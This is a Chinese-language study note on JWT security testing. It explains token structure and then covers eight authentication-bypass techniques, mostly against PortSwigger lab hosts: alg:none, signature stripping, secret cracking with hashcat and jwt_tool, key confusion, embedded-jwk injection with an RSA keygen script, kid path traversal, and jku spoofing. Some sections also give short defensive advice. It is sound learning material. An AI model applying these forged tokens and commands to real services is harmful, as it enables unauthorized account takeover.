---
created: 2025-06-13T22:41
updated: 2026-12-12T16:49
---
# 前置知识

- JWS：Signed JWT，签名过的JWT
- JWK：JWT的密钥，也就是我们常说的SECRET
- JWKS：一个包含一组 JWK 的 JSON 对象
- JWE：Encrypted JWT部分payload经过加密的JWT
- X.509标准：X.509标准是密码学里公钥证书的格式标准，包括TLS/SSL(WWW万维网安全浏览的基石)在内的众多Internet协议都应用了X.509证书）

## JWT基本结构

JSON Web Token（JWT）是一个开放标准（RFC 7519），用于在双方之间安全地表示声明。JWT是一种无状态的认证机制,通常用于授权和信息交换。

### Header

Header包含了JWT使用的算法和类型等元数据信息，通常使用JSON对象表示并使用Base64编码
Header中通常包含两个字段：alg和typ

- `alg(algorithm)`：指定了使用的加密算法，常见的有HMAC(HS256)、RSA(RS256)和ECDSA等算法
- `typ(type)`：指定了JWT的类型，通常为JWT
- `kid(Key ID)`(可选)：用于指定用于签名 JWT 的密钥的 ID。当有多个密钥时，这可以帮助接收方识别应该使用哪个密钥来验证签名
- `jku(JWK Set URL)`(可选)：提供一个 URL，指向包含用于签名 JWT 的 JSON Web Key (JWK) 集
- `x5u(X.509 URL)`(可选):提供一个 URL，指向包含用于签名 JWT 的 X.509 公钥证书链

下面是一个示例Header：

```json
{
  "alg": "HS256",
  "typ": "JWT"
}
```

其中alg指定了使用HMAC-SHA256算法进行签名，typ指定了JWT的类型为JWT

### Payload

Payload包含了JWT的主要信息，通常使用JSON对象表示并使用Base64编码
Payload中包含三个类型的字段：

- 公共声明(Public Claims)：是自定义的字段，用于传递非敏感信息，例如:用户ID、角色等
- 私有声明(Private Claims)：是自定义的字段，用于传递敏感信息，例如密码、信用卡号等
- 注册声明(Registered Claims)：预定义的标准字段，包含了一些JWT的元数据信息，例如:发行者、过期时间等

下面是一个示例Payload：

```json
{
  "sub": "1234567890",
  "name": "John Doe",
  "iat": 1516239022
}
```

- `sub(Subject)`：表示主题，即这个 JWT 所代表的用户或其他实体。通常是用户的唯一标识符（例如用户ID）
- name：一个公共声明，表示名称
- `iat(Issued At)`：表示JWT的签发时间，Unix时间戳
- `iss(Issuer)`：JWT 的签发者，通常是一个 URL 或字符串，用于标识哪个实体签发了这个JWT
- `and(Audience)`：JWT的接受者，即这个 JWT 预期的使用者或应用程序。可以是一个字符串或字符串数组
- `exp(Expiration Time)`：JWT 的过期时间。一个 Unix 时间戳（自 1970 年 1 月 1 日 00:00:00 UTC 起的秒数），表示 JWT 在此时间后不再有效
- `nbf(Not Before)`：JWT 的生效时间。一个 Unix 时间戳，表示 JWT 在此时间之前不能被接受和处理
- `jti(JWT ID)`：JWT 的唯一标识符。这个 ID 在所有 JWT 中应该是唯一的，可以用于防止重放攻击

### Signature

Signature是使用指定算法对Header和Payload进行签名生成的，用于验证JWT的完整性和真实性，Signature的生成方式通常是将Header和Payload连接起来然后使用指定算法对其进行签名，最终将签名结果与Header和Payload一起组成JWT，Signature的生成和验证需要使用相同的密钥

下面是一个示例Signature：

```
HMACSHA256(base64UrlEncode(header) + "." +base64UrlEncode(payload),secret)
```

其中HMACSHA256是使用HMAC SHA256算法进行签名，header和payload是经过Base64编码的Header和Payload，secret是用于签名和验证的密钥，最终将Header、Payload和Signature连接起来用句点（`.`）分隔就形成了一个完整的JWT，下面是一个示例JWT，其中第一部分是Header，第二部分是Payload，第三部分是Signature

> 注意：JWT 中的每一部分都是经过Base64编码的，但并不是加密的，因此JWT中的信息是可以被解密的

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.
eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.
SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
```

下面是一个JWT在线构造和解构的平台：https://jwt.io/
![image-20250613231630946](image_JWT安全测试/image-20250613231630946.png)

# 利用方式

## 一、未校验签名

网站没有验证JWT签名，攻击者可以对JWT内容任意更改，举例如下，当存取admin页面时，返回只有administrator帐户才能使用

```
GET /admin HTTP/1.1
Host: 0a36001b04ccef7bc0a7741d006c0066.web-security-academy.net
Cookie:session=eyJraWQiOiI0ZjY1MzkzNC0yMTM3LTQzNGItYjE0OC0yNzg4Y2Y0OGRlMWYiLCJhbGciOiJSUzI1NiJ9.eyJpc3MiOiJwb3J0c3dpZ2dlciIsInN1YiI6IndpZW5lciIsImV4cCI6MTY1NjU3ODQxNH0.Hp6sPpaIOCVwA34Eb2-h_pU2r6dUH_ZptjPt07uvKcF6z7PGUKWTV6ZQqXMoArudgF2E0WyAP0BYzoYZ1M4WVu4tUY3v_1Tnbf7-H_EqIDihcQ6KuxNaXNNPZw22GGvVgUdCsy3XgfZFH_LY5raFPpjavJ5aAOcqXG58zQlFYWcU5Kye2xB5AczvbDEDnpvQk00ygPBPSnXbV4JIk1jRJDM1suI5LN_tKn7LD_oBOwRGaJtreNekpV-8NXqbxzfjgVqAmHhQz6ZDxV-5LmiHT9yXVX7PdsUt5xhfrZYkTd_s8n6s0RvHvR1gwueVCplJqecZRRCkaAzwF9O1M9GwPw
Cache-Control: max-age=0
```

Payload部分如下

```
{"iss":"portswigger","sub":"wiener","exp":1656578414}
```

修改为administrator

```
{"iss":"portswigger","sub":"administrator","exp":1656578414}
```

此时token里这部份会变成eyJpc3MiOiJwb3J0c3dpZ2dlciIsInN1YiI6ImFkbWluaXN0cmF0b3IiLCJleHAiOjE2NTY1Nzg0MTR9
送出编辑token后的请求，可成功存取admin界面

```
GET /admin HTTP/1.1
Host: 0a36001b04ccef7bc0a7741d006c0066.web-security-academy.net
Cookie:session=eyJraWQiOiI0ZjY1MzkzNC0yMTM3LTQzNGItYjE0OC0yNzg4Y2Y0OGRlMWYiLCJhbGciOiJSUzI1NiJ9.eyJpc3MiOiJwb3J0c3dpZ2dlciIsInN1YiI6ImFkbWluaXN0cmF0b3IiLCJleHAiOjE2NTY1Nzg0MTR9.Hp6sPpaIOCVwA34Eb2-h_pU2r6dUH_ZptjPt07uvKcF6z7PGUKWTV6ZQqXMoArudgF2E0WyAP0BYzoYZ1M4WVu4tUY3v_1Tnbf7-H_EqIDihcQ6KuxNaXNNPZw22GGvVgUdCsy3XgfZFH_LY5raFPpjavJ5aAOcqXG58zQlFYWcU5Kye2xB5AczvbDEDnpvQk00ygPBPSnXbV4JIk1jRJDM1suI5LN_tKn7LD_oBOwRGaJtreNekpV-8NXqbxzfjgVqAmHhQz6ZDxV-5LmiHT9yXVX7PdsUt5xhfrZYkTd_s8n6s0RvHvR1gwueVCplJqecZRRCkaAzwF9O1M9GwPw
Cache-Control: max-age=0
```

## 	二、CVE-2015-9235 JWT无签名/禁用哈希

JWT 第一部分含有 alg 字段，该字段指定生成签名采用哪种哈希算法，该站使用的是 HS256，可将该字段篡改为none，某些 JWT 的实现，一旦发现 alg 为 none，将不再生成哈希签名，自然不存在校验签名一说。

```
{"kid":"4f653934-2137-434b-b148-2788cf48de1f","alg":"none"}
```

```
GET /admin HTTP/1.1
Host: 0a36001b04ccef7bc0a7741d006c0066.web-security-academy.net
Cookie:session=eyJraWQiOiI0ZDY1YmNlOS00NDM2LTQ0Y2YtODQ3NS1hMjk3NzE5YzUyODEiLCJhbGciOiJub25lIn0.eyJpc3MiOiJwb3J0c3dpZ2dlciIsInN1YiI6ImFkbWluaXN0cmF0b3IiLCJleHAiOjE2NTY1Nzg0MTR9.
Cache-Control: max-age=0
```

使用python的jwt库生成无签名类型的jwt

```
import jwt
jwt.encode({'user':'admin','action':'upload'},algorithm='none',key='')
```

### jwt_tool

```
python3 jwt_tool.py <JWT> -A
```

## 三、弱密钥 暴力破解对称式加密签名

### hashcat

泄露的密钥字典：https://github.com/wallarm/jwt-secrets/blob/master/jwt.secrets.list

使用hashcat破解

```
hashcat -a 0 -m 16500 <jwt> <wordlist>
```

### jwt_tool

```
python jwt_tool.py <JWT> -C -d <wordlist>
```

https://github.com/ticarpi/jwt_tool

## 四、CVE-2016-5431 密钥混淆攻击

事实上许多库对签名/验证 HMAC 对称加密密钥使用的变量名称是相同的，以及包含用于验证 RSA 签名令牌的公钥的密钥，通过将算法调整为HMAC变体（HS256/HS384/HS512）并使用公开可用的公钥对其进行签名，我们可以诱骗服务使用秘密变量中的硬编码公钥验证 HMAC 令牌（默认情况配置中JWT有多种解密算法）。

```
eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJsb2dpbiI6InRpY2FycGkifQ.I3G9aRHfunXlZV2lyJvWkZO0I_A_OiaAAQakU_kjkJM
```

```
{“typ”：“JWT”，“alg”：“HS256”}
{“login”：“ticarpi”}
```

### jwt_tool

```
python3 jwt_tool.py JWT_HERE -K -pk my_public.pem
```

防御方式

- JWT 配置应仅允许 HMAC 算法或公钥算法，而不能同时允许两者

## 五、CVE-2018-0114 密钥注入攻击

包含内联公钥

```
eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsImp3ayI6eyJrdHkiOiJSU0EiLCJraWQiOiJURVNUIiwidXNlIjoic2lnIiwiZSI6IkFRQUIiLCJuIjoidTdzRU00RmlvT3J6ODFPSENBUGRUZjNncUc4dm12NVJOUndTd0t4X3RqMHBsRjlrdmtEUHVMTDRVa3JqTnVCMWNHdU1hanFxR0xTZXpRQ0xBWmRldC0td3FSbVRfVGNVeGtieVZMV1JiUUg5UWNJRVM0UXpuc20yckR0Wnp4U1VHNnVlNzBBRm1EZkdiSkVQMGI5Nkllc0JfNlBTOS1FWXdLXzl5X3ZwRTloZTNNTUo4WEROSVM5amNSUkNqc21DVldQb1BGX01NcUZjZmZfeWZPNDRPQkVSZWdOOHB2b19UX3Bial91ZkU2X1pGek80VUl6QkNzRUR4RE5mZk9RRkdNRzZoaXRjQm8wTmJSUkFVYUY3dmhMYVRkQjNjRXdPLWVoNEZpSm9nRVRMZGxPRVFXRlZCZldLUWh1YWJEU0FnWGZQOUNXbXh1Smg5YzNRX0tMZFF3In19.eyJsb2dpbiI6InRpY2FycGkifQ.jFu8Kewp-tJ4uLVTRm6D5wBkbikNtLufGHa8ZmEutAZyrPETaD5JaLHZ8Mlw6zBxCNKzmAXbEaDGtNoQ6rfIGHwiTwzk2C897HNR-vwTAyHh7lAgixelqrlkAP7OBWEALH_u7QuIDZpu79V4Aur9CzYai9UvaLqsHhFLf4Gwha9CGV68BnO_Cxye_5vRhzcWEPXIAp8DQMHEDovS6NF_CTEvKA8I6jp2nb726m0nLJo-WWKlCF0UNwSGZ3R3A0YFPL-I1Ld6_8W2dIZRKt4PAtEAPde-RIyf9vKWaHsQDaxnI40xxN3IwvkB2-nDUaTLZtVwBBiTEMoUrkoNTY6XKg
```

```
{"typ":"JWT","alg":"RS256","jwk":{"kty":"RSA","kid":"TEST","use":"sig","e":"AQAB","n":"u7sEM4FioOrz81OHCAPdTf3gqG8vmv5RNRwSwKx_tj0plF9kvkDPuLL4UkrjNuB1cGuMajqqGLSezQCLAZdet--wqRmT_TcUxkbyVLWRbQH9QcIES4Qznsm2rDtZzxSUG6ue70AFmDfGbJEP0b96IesB_6PS9-EYwK_9y_vpE9he3MMJ8XDNIS9jcRRCjsmCVWPoPF_MMqFcff_yfO44OBERegN8pvo_T_pbj_ufE6_ZFzO4UIzBCsEDxDNffOQFGMG6hitcBo0NbRRAUaF7vhLaTdB3cEwO-eh4FiJogETLdlOEQWFVBfWKQhuabDSAgXfP9CWmxuJh9c3Q_KLdQw"}}{"login":"ticarpi"}
```

可以发现"jwk"参数并不在上面提到的Header中包含
jwk：允许直接在 JWT 头部嵌入用于签名或加密的密钥
kty：密钥类型，“RSA”表示这是一个RSA密钥
use：“sig”表示这个密钥用于签名
e：公有指数（通常是 AQAB，它是 65537 的 Base64Url 编码）公钥和私钥都会包含这个参数
n：模数，公钥和私钥都会包含这个参数

生成RSA密钥对的脚本

```python
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.backends import default_backend
import os
import base64
import json # 用于构造JWK示例

def generate_rsa_key_pair_for_cve_study(private_key_filename="attacker_private_key.pem", public_key_filename="attacker_public_key.pem"):
    """
    生成一个 RSA 密钥对，保存到文件，并提取/显示其公钥的 e 和 n 值，
    以帮助理解 CVE-2018-0114 攻击中 JWK 的构造。

    Args:
        private_key_filename (str): 私钥保存的文件名。
        public_key_filename (str): 公钥保存的文件名。
    """
    print("--- 正在生成 RSA 密钥对用于 CVE-2018-0114 学习 ---")

    # 1. 生成 RSA 私钥
    # 这是攻击者生成自己的密钥对的步骤
    private_key = rsa.generate_private_key(
        public_exponent=65537, # 常见的公有指数
        key_size=2048,         # 密钥长度
        backend=default_backend()
    )
    print(f"RSA 私钥生成成功，长度为 {private_key.key_size} 位。")

    # 2. 从私钥中获取公钥
    public_key = private_key.public_key()
    print("已从私钥中提取出对应的公钥。")

    # 3. 将私钥保存到文件 (用于攻击者签名)
    private_pem = private_key.private_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PrivateFormat.PKCS8,
        encryption_algorithm=serialization.NoEncryption() # 为了方便演示，不加密
    )
    with open(private_key_filename, "wb") as f:
        f.write(private_pem)
    print(f"私钥已成功保存到文件: {os.path.abspath(private_key_filename)}")

    # 4. 将公钥保存到文件 (通常不会直接用这个文件，而是提取 e 和 n 嵌入 JWT 头部)
    public_pem = public_key.public_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PublicFormat.SubjectPublicKeyInfo
    )
    with open(public_key_filename, "wb") as f:
        f.write(public_pem)
    print(f"公钥已成功保存到文件: {os.path.abspath(public_key_filename)}")

    # 5. 提取并显示公钥的 e 和 n 值
    print("\n--- 提取公钥参数 e 和 n ---")
    rsa_public_numbers = public_key.public_numbers()
    
    n_value = rsa_public_numbers.n # 模数
    e_value = rsa_public_numbers.e # 公有指数

    print(f"公有指数 (e) 整数值: {e_value}")
    print(f"模数 (n) 整数值: {n_value}")

    # 6. 将 e 和 n 转换为 Base64Url 编码 (JWT JWK 头部所需格式)
    # 注意 Base64Url 需要特殊处理填充和字符替换
    n_bytes = n_value.to_bytes((n_value.bit_length() + 7) // 8, 'big')
    e_bytes = e_value.to_bytes((e_value.bit_length() + 7) // 8, 'big')

    n_b64url = base64.urlsafe_b64encode(n_bytes).decode('utf-8').rstrip('=')
    e_b64url = base64.urlsafe_b64encode(e_bytes).decode('utf-8').rstrip('=')

    print(f"\n--- 用于 JWT JWK 头部参数 ---")
    print(f"Base64Url 编码的公有指数 (e): {e_b64url}")
    print(f"Base64Url 编码的模数 (n): {n_b64url}")

    # 7. 演示如何构造一个包含攻击者公钥的 JWT Header (JSON 格式)
    # 攻击者会将这个 JSON 头部 Base64Url 编码后放到伪造 JWT 的第一部分
    attack_jwk_header = {
        "typ": "JWT",
        "alg": "RS256",
        "jwk": {
            "kty": "RSA",
            "kid": "ATTACKER_KEY", # 攻击者定义的密钥ID
            "use": "sig",
            "e": e_b64url,
            "n": n_b64url
        }
    }
    print("\n--- 攻击者伪造的 JWT Header (JSON 格式示例) ---")
    print(json.dumps(attack_jwk_header, indent=2))

    print("\n--- 密钥对生成、保存及参数提取完成 ---")

if __name__ == "__main__":
    generate_rsa_key_pair_for_cve_study()
```

```
{"typ":"JWT","alg":"RS256","jwk":{"kty":"RSA","kid":"TEST","use":"sig","e":"AQAB","n":"u7sEM4FioOrz81OHCAPdTf3gqG8vmv5RNRwSwKx_tj0plF9kvkDPuLL4UkrjNuB1cGuMajqqGLSezQCLAZdet--wqRmT_TcUxkbyVLWRbQH9QcIES4Qznsm2rDtZzxSUG6ue70AFmDfGbJEP0b96IesB_6PS9-EYwK_9y_vpE9he3MMJ8XDNIS9jcRRCjsmCVWPoPF_MMqFcff_yfO44OBERegN8pvo_T_pbj_ufE6_ZFzO4UIzBCsEDxDNffOQFGMG6hitcBo0NbRRAUaF7vhLaTdB3cEwO-eh4FiJogETLdlOEQWFVBfWKQhuabDSAgXfP9CWmxuJh9c3Q_KLdQw"}}{"login":"admin"}
```

将新伪造的Header和Payload连接，再用alg中指定的算法加密，即RS256，完成对Signature的构造

```
RS256(Base64Url(New_Header).Base64Url(Modified_Payload),attacker_private_key)
```

### jwt_tool

```
python3 jwt_tool.py JWT_HERE -I
```

防御

JWT 配置应显式定义接受哪些公钥进行验证

## 六、CVE-2020-28042 空签名攻击

此攻击针对易受攻击的库中的逻辑错误，当签名长度为零时，这些库无法处理签名验证检查。类似`alg: none`，JWT中省略了第二个点之后签名的内容，算法alg不变，如：

```
eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJsb2dpbiI6InRpY2FycGkifQ
```

```
{"typ":"JWT","alg":"HS256"}
{"login":"ticarpi"}
```

防御
应该针对此问题修补 JWT 库

## 七、kid注入绕过对称式加密签名

服务器可能使用几个密钥来签署不同种类的数据，因此JWT的报头可能包含kid(密钥id)参数，这有助于服务器在验证签名时确定使用哪个密钥，验证密钥通常存储为一个JWK集，在这种情况下服务器可以简单地查找与令牌具有相同kid的JWK，然而`JWS规范没有为这个ID定义具体的结构——它只是开发人员选择的任意字符串`，例如:它们可能使用kid参数指向数据库中的特定条目，甚至是文件的名称，如果这个参数也容易受到目录遍历的攻击，攻击者可能会迫使服务器使用其文件系统中的任意文件作为验证密钥

```
{
    "kid": "../../../../../../../dev/null",
    "typ": "JWT",
    "alg": "HS256"
}
{
	"sub": "administrator"
}
```

使用burp插件JWT Editor生成一个随机密钥，修改k值为"AA=="即为none，使用该密钥对上面的内容进行签名

```
{
    "kty": "oct",
    "kid": "dbe5c249-59be-4c49-b4e6-15a09b9607a3",
    "k": "AA=="
}
```

因为"/dev/null"文件名与"AA=="一致都为null，对称密钥，所以可以成功绕过

防御
应在应用程序中为“kid”值提供设置参数，并在处理之前丢弃偏离此参数的输入

## 八、JWKS欺骗 jku/x5u绕过

此攻击使用“jku”和“x5u”标头值，这些标头值指向用于验证非对称签名令牌的 JWKS 文件或 x509 证书（通常本身位于 JWKS 文件中）的 URL。通过将“jku”或“x5u”URL 替换为包含公钥的攻击者控制的 URL，攻击者可以使用配对的私钥对令牌进行签名，并让服务检索恶意公钥并验证令牌

```
eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsImprdSI6Imh0dHBzOi8vdGljYXJwaS5jb20vandrcy5qc29uIn0.eyJsb2dpbiI6InRpY2FycGkifQ.FgnNEj7qm6PPQCCL_f6krxcTSg4uKJSOQf2kTNOQQty25o9ON1SkEpuRgbg54TOjBz7hoqCKc9qRP6GcFy4-5vPVh_lk8x9lQmm7A34Bqkmr41Y8oCIKzlxrdqRxm-gVRkrAXti5slICzRijThkTixe2oem4_q4_8jP01jjuVTK-h3h2ZBQ7GvICEbOTv2ffd_IB-EF6Aua4Mt1164SNamvq3XQ58pLRuZCiR2wjoj1rJ8IkND3pRfg-ziYc86RSLEqq44HCQZ9Suq2r9XGrPkKUE30O6hFCrWJYfaQUTAya8PndhxWrgV5WRzIHYA9Br0kQ29q0DUz-GESLRaK2Ww
```

```
{“typ”：“JWT”，“alg”：“RS256”， “jku”：“https://ticarpi.com/jwks.json”}.
{“login”：“ticarpi”}。
[使用新私钥签名;公钥已导出]
```

也就是说“jku”或“x5u”URL中的签名密钥是攻击者自己生成且知道的，这样服务器就会使用攻击者生成的公钥进行验证，而攻击者本身又拥有私钥，因此可以修改任何数据并且通过验证

### jwt_tool

```
python3 jwt_tool.py JWT_HERE -S -u http://example.com/jwks.json
```

防御
JWT 配置应显式定义允许哪些 JWKS 文件/URL
